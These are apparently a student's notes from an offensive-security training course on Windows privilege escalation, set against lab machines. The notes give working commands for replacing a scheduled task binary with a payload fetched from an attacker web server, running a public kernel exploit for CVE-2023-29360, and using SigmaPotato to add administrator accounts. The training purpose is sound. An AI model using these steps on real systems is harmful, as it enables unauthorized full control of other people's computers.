# Module 17.3 + 17.4 — OffSec portal capture

Source: https://portal.offsec.com/courses/pen-200-44065/learning/windows-privilege-escalation-45276/windows-privilege-escalation-185069
Signed in as nufe. Read-only. Truncations that appear as `...` are from the portal itself.

## 17.3. Abusing Other Windows Components
Objectives:
- Leverage Scheduled Tasks to elevate privileges
- Understand the different types of exploits leading to privilege escalation
- Abuse privileges to execute code as privileged user accounts

Previous LU abused Windows services; this LU covers Scheduled Tasks and exploits targeting Windows itself.

### 17.3.1. Scheduled Tasks
Windows Task Scheduler runs automated tasks (clean-up, updates). Tasks have one or more triggers (condition: time/date, startup, logon, Windows event) that cause one or more actions (program/script). Other configs live in Conditions, Settings, General tabs.

Three vital questions for privesc:
1. As which user (principal) does the task run? (SYSTEM / admin = useful; current user = not elevated)
2. What triggers? (past-only trigger = not viable; far-future = mention in report, look elsewhere for the exam window)
3. What actions run? (usually replace binary / plant missing DLL, same tactics as services)

Lab: RDP as steve / securityIsNotAnOption++++++ to CLIENTWK220, open PowerShell.
Enumerate: Get-ScheduledTask or schtasks /query. Use:
  schtasks /query /fo LIST /v
Seek: Author, TaskName, Task To Run, Run As User, Next Run Time.

Example task \Microsoft\CacheCleanup:
- Author: CLIENTWK220\daveadmin
- Task To Run: C:\Users\steve\Pictures\BackendCacheCleanup.exe
- Start In: C:\Users\steve\Pictures
- Run As User: daveadmin
- Last/Next Run Time ~ every minute; Schedule Type: One Time Only, Minute

icacls on the exe:
  C:\Users\steve\Pictures\BackendCacheCleanup.exe NT AUTHORITY\SYSTEM:(I)(F)
  BUILTIN\Administrators:(I)(F)
  CLIENTWK220\steve:(I)(F)
  CLIENTWK220\offsec:(I)(F)
→ steve has Full Access (F) because the file is under his home.

Replace with adduser.exe (Python3 web server + iwr), back up original:
  iwr -Uri http://192.168.48.3/adduser.exe -Outfile BackendCacheCleanup.exe
  move .\Pictures\BackendCacheCleanup.exe BackendCacheCleanup.exe.bak
  move .\BackendCacheCleanup.exe .\Pictures\
Wait ~1 minute, verify:
  net user  → dave2 present
  net localgroup administrators → dave2 member

Wrap: same tactic as Service Binary Hijacking, but against scheduled-task actions. Learned how to enumerate tasks and which properties matter.

### 17.3.2. Using Exploits
Three kinds of exploits for privesc:
1. Application-based: installed apps with vulns (from "Locating Public Exploits"); if they run as admin and you get code exec → privesc.
2. Windows Kernel: research/exploit techniques are advanced; enough for this Module to know they exist and can be used for privesc. CAUTION: kernel exploits can easily crash a system. Check rules of engagement; may not be allowed if disruption is out of scope. Don't abstain entirely — have the right mindset. Prefer source available; test on a clone of the target first.
3. Abuse certain Windows privileges (e.g. SeImpersonatePrivilege) to run as a privileged account.

#### Kernel exploit example
RDP as steve / securityIsNotAnOption++++++. whoami /priv → no special privileges.
Enumerate OS + patches:
  systeminfo  → Windows 11 Pro, 10.0.22621 Build 22621 (22H2)
  Get-CimInstance -Class win32_quickfixengineering | Where-Object { $_.Description -eq "Security Update" }
  → KB5025239, KB5025749, KB5017233 (few security updates)
MSRC shows kernel EoP vulns being patched. Located public exploit for CVE-2023-29360 (source + precompiled). MSRC patch = KB5027215 — NOT present on target.
Exploit already on Desktop:
  cd .\Desktop\ ; dir → CVE-2023-29360.exe
Run:
  whoami → clientwk220\steve
  .\CVE-2023-29360.exe  → elevates; whoami → nt authority\system
Notes: only use when source is available (ensure nothing malicious); if allowed, test on a clone first so the system won't crash.

#### SeImpersonatePrivilege / Potato-family
Non-priv users with certain privileges (SeImpersonatePrivilege, also SeBackupPrivilege, SeAssignPrimaryToken, SeLoadDriver, SeDebug) can abuse them for privesc. Focus: SeImpersonatePrivilege — lets you leverage a token with another security context (impersonate another account under the right circumstances). Default assignees: local Administrators, LOCAL SERVICE, NETWORK SERVICE, SERVICE. Microsoft added it to prevent unauthorized users from creating a service/server app that impersonates connecting clients (RPC, named pipes).
Rare on standard users in pentests; common when you get code exec via IIS (LocalService / LocalSystem / NetworkService / ApplicationPoolIdentity all have SeImpersonatePrivilege). Same for other Windows services.

Named pipes: local/remote IPC. Named pipe server creates a pipe; client connects by name (can be remote). Once a client connects, the server with SeImpersonatePrivilege can impersonate that client after capturing auth. Abuse: find a privileged process, coerce it to connect to a controlled named pipe, then impersonate and operate in its security context.

Tool: SigmaPotato — Potato-family variation that coerces NT AUTHORITY\SYSTEM onto a controlled named pipe. Use when you have code exec as a user with SeImpersonatePrivilege → run commands / interactive shell as SYSTEM.

Lab: bind shell port 4444 on CLIENTWK220 as dave.
  whoami /priv → SeImpersonatePrivilege Enabled
Kali: wget SigmaPotato.exe (v1.2.6 64-bit from tylerdotrar/SigmaPotato releases), python3 -m http.server 80.
On target:
  powershell ; iwr -uri http://192.168.48.3/SigmaPotato.exe -OutFile SigmaPotato.exe
  .\SigmaPotato "net user dave4 lab /add"   → success
  net user → dave4 present
  .\SigmaPotato "net localgroup Administrators dave4 /add" → success
  net localgroup Administrators → dave4 member
Other Potato-family tools worth studying: RottenPotato, SweetPotato, JuicyPotato, GodPotato.

Summary of 17.3.2: kinds of exploits; SeImpersonatePrivilege + named pipes; SigmaPotato → SYSTEM.

## 17.4. Wrapping Up
(no 17.4.x subsections)
Covered: manual + automated enumeration for sensitive info / situational awareness; three methods abusing Windows services; scheduled tasks + exploit types for privesc.
These are some of the most common Windows privesc methods. Many more exist (e.g. privileged file writes). Landscape keeps evolving — new vectors continuously discovered. Sometimes good security posture / defensive tech blocks privesc; then pivot using techniques from other Modules and attack other systems/services.
